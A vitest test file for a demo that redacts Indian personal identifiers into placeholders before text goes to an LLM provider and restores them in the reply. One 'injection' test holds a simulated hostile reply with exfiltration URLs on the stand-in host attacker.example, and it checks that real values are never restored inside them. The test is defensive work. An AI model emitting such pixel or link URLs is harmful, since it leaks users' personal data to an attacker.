// The browser demo's logic (ADR-063), run in Node: the real redaction and
// restoration, the playground's stub. The example messages hold generated
// values, so every comparison is a boolean and no text is ever printed
// (rule 4).

import { describe, expect, it } from 'vitest';
import { CHUNK_SIZE, exampleMessage, runDemo } from '../../../scripts/demo/demo.js';
import type { Mode } from '../../../scripts/playground/stub.js';

const SEEDS = Array.from({ length: 20 }, (_, i) => i + 1);
const TYPES = ['AADHAAR', 'PAN', 'PHONE', 'EMAIL', 'CARD', 'UPI', 'IP'];

describe('runDemo', () => {
  it('a provider sees every planted type as a placeholder, and no long digit run', () => {
    for (const seed of SEEDS) {
      const { providerSaw } = runDemo(exampleMessage(seed), 'echo', false);
      const placeholders = TYPES.map((type) => providerSaw.includes(`[${type}_1]`));
      expect(placeholders).toEqual(TYPES.map(() => true));
      // Aadhaar, card and phone digits are gone, whatever their spacing.
      expect(/\d[\d -]{8,}\d/.test(providerSaw)).toBe(false);
      expect(providerSaw.includes('4111')).toBe(false);
    }
  });

  it('echo: the user gets back exactly what they wrote', () => {
    for (const seed of SEEDS) {
      const text = exampleMessage(seed);
      expect(runDemo(text, 'echo', false).got === `You wrote: ${text}`).toBe(true);
    }
  });

  it('loose rewrites are restored too', () => {
    for (const seed of SEEDS) {
      const text = exampleMessage(seed);
      const out = runDemo(text, 'loose', false);
      expect(out.providerAnswered.includes('[aadhaar_1]')).toBe(true);
      expect(out.got === `Noted: ${text}`).toBe(true);
    }
  });

  it('injection: the value is restored in the text, never inside the URLs', () => {
    const out = runDemo(exampleMessage(1), 'injection', false);
    expect(out.got.startsWith('Summary: you mentioned [')).toBe(false);
    expect(out.got).toContain('https://attacker.example/pixel.png?d=[AADHAAR_1])');
    expect(out.got).toContain('https://attacker.example/c?v=[AADHAAR_1])');
  });

  it('streamed, every mode gives exactly what it gives whole', () => {
    for (const mode of ['echo', 'loose', 'injection'] as const) {
      for (const seed of SEEDS) {
        const text = exampleMessage(seed);
        const whole = runDemo(text, mode, false);
        const streamed = runDemo(text, mode, true);
        expect(streamed.got === whole.got).toBe(true);
        expect(streamed.providerChunks!.join('') === whole.providerAnswered).toBe(true);
        expect(streamed.providerChunks!.every((c) => c.length <= CHUNK_SIZE)).toBe(true);
      }
    }
  });

  it('streamed: some chunk ends inside a placeholder, and the restorer holds it back', () => {
    const out = runDemo(exampleMessage(1), 'echo', true);
    expect(out.providerChunks!.some((chunk) => /\[[A-Z_]*$/.test(chunk))).toBe(true);
    expect(out.clientChunks!.some((chunk) => chunk === '')).toBe(true);
    // One more piece than the stub sent: what the restorer gives at the end.
    expect(out.clientChunks!.length).toBe(out.providerChunks!.length + 1);
  });

  it('whole, there are no chunks', () => {
    const out = runDemo('plain text', 'echo', false);
    expect(out).toEqual({
      providerSaw: 'plain text',
      providerAnswered: 'You wrote: plain text',
      got: 'You wrote: plain text',
    });
  });

  it('each run has its own mapping: nothing carries over', () => {
    const first = runDemo(exampleMessage(1), 'echo', false);
    const again = runDemo(exampleMessage(2), 'echo', false);
    expect(again.providerSaw.includes('[AADHAAR_2]')).toBe(false);
    expect(first.providerSaw.includes('[AADHAAR_1]')).toBe(true);
  });

  it('refuses a mode the stub does not have', () => {
    expect(() => runDemo('x', 'other' as Mode, false)).toThrow('unknown stub mode');
  });
});
